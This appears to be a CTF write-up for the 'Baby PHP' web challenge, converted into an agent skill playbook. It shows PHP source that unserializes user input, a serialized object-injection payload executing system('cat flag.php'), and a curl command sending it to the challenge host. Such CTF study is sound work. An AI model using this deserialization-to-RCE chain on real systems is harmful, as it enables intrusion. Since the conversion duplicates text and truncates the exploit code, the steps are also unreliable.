---
id: challenge-baby-php-562c61
name: Baby PHP
description: Solved by: @siunam 4 solves / 894 points Author: @ppcc Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: web
triggers: [baby php, deserialization, hkust firebird ctf competition 2025, baby, php]
tools: [curl, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-c1b991227909
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Baby PHP

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-c1b991227909.json` (`TECH-4697C6DA2E09B027`)
**Source validation:** `imported`

## When to use

- Baby PHP
- deserialization
- HKUST Firebird CTF Competition 2025

## Steps

### 1. Enumeration

Index page: In here, we are given the PHP source code of this page. After a quick look, we need to provide a GET parameter called payload, otherwise it'll call PHP function highlight_file to show the source code of this PHP script: If we have provided the payload parameter, it'll deserialize it via PHP function unserialize (The deserialization errors are suppressed via the @ error control operator): With that said, this PHP script basically allows us to perform PHP object injection, or commonly

```bash
class A
{
    public $class;
    
    public function __destruct() 
    {
        $this->class->func();
    }
}
```

**Expected:** [...] if (!isset($_GET['payload'])) { highlight_file(__FILE__); exit; } ... [...] $payload = $_GET['payload']; $a = @unserialize($payload); exit; ... class E { [...] public function __call($method, $args) { if ($this->i === $this->j and $this->i !== $this->j) { echo file_get_contents( __DIR__ . "/flag.php" ); } } }

### 2. Enumeration (command 2)

Index page: In here, we are given the PHP source code of this page. After a quick look, we need to provide a GET parameter called payload, otherwise it'll call PHP function highlight_file to show the source code of this PHP script: If we have provided the payload parameter, it'll deserialize it via PHP function unserialize (The deserialization errors are suppressed via the @ error control operator): With that said, this PHP script basically allows us to perform PHP object injection, or commonly

```bash
class E {
    public $i;
    public $j;

    public function __call($method, $args) {
        if ($this->i === $this->j and $this->i !== $this->j) {
            echo file_get_contents( __DIR__ . "/flag.php" );
        }
    }
}
```

**Expected:** [...] if (!isset($_GET['payload'])) { highlight_file(__FILE__); exit; } ... [...] $payload = $_GET['payload']; $a = @unserialize($payload); exit; ... class E { [...] public function __call($method, $args) { if ($this->i === $this->j and $this->i !== $this->j) { echo file_get_contents( __DIR__ . "/flag.php" ); } } }

### 3. Enumeration (command 3)

Index page: In here, we are given the PHP source code of this page. After a quick look, we need to provide a GET parameter called payload, otherwise it'll call PHP function highlight_file to show the source code of this PHP script: If we have provided the payload parameter, it'll deserialize it via PHP function unserialize (The deserialization errors are suppressed via the @ error control operator): With that said, this PHP script basically allows us to perform PHP object injection, or commonly

```bash
class D {
    public $msgA;
    public $msgB;
    public $msgC;

    public function __call($method, $args) 
    {
        // Same message same hash
        if (FALSE == $condition1 = ($this->msgA == $this->msgB and hash('md5', $this->msgA) == hash('md5', $this->msgB))) {
            return;
        }

        // Different message same hash
        if (FALSE == $condition2 = ($this->msgB !== $this->msgC and hash('md5', $this->msgB) == hash('md5', $this->msgC))) {
            return;
        }

        // Same message different hash
        if (FALSE == $condition3 = ($this->msgC == $this->msgA and hash('md5', $this->msgC) !== hash('md5', $this->msgA))) {
            return;
        }

        // Additional check if all the conditions are met
        $final_condition = $condition1 and $condition2 and $condition3 and $this->msgA === $this->msgB and $this->msgB === $this->msgC and
            hash('md5', $this->msgA) === hash('md5', $this->msgB) and hash('md5', $this->msgB) === hash('md5', $this->msgC);

        if ($final_condition) {
            echo file_get_contents( __DIR__ . "/flag.php" );
        }
    }
}
```

**Expected:** [...] if (!isset($_GET['payload'])) { highlight_file(__FILE__); exit; } ... [...] $payload = $_GET['payload']; $a = @unserialize($payload); exit; ... class E { [...] public function __call($method, $args) { if ($this->i === $this->j and $this->i !== $this->j) { echo file_get_contents( __DIR__ . "/flag.php" ); } } }

### 4. Exploitation

Armed with above information, we can craft the following serialized object string to gain RCE! payload.php Flag: <REDACTED_FLAG>

```bash
class = new B();
$a->class->command = "system('cat flag.php');";
$a->class->guess = 1; // this could be any integer value
$a->class->random_number = &$a->class->guess; // bypass the for loop check

$serialized = serialize($a);
echo $serialized;
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Baby-PHP)-[2025.01.13|17:31:31(HKT)] └> php payload.php O:1:"A":1:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}} [...]

### 5. Exploitation (command 2)

Armed with above information, we can craft the following serialized object string to gain RCE! payload.php Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Baby-PHP)-[2025.01.13|17:33:41(HKT)]
└> curl --get http://phoenix-chal.firebird.sh:36010/ --data-urlencode "payload=O:1:\"A\":1:{s:5:\"class\";O:1:\"B\":3:{s:7:\"command\";s:23:\"system('cat flag.php');\";s:5:\"guess\";i:1;s:13:\"random_number\";R:4;}}"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Baby-PHP)-[2025.01.13|17:31:31(HKT)] └> php payload.php O:1:"A":1:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}} [...]

## Placeholders to review

`FALSE`, `HKUST`, `PHP`, `HKT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
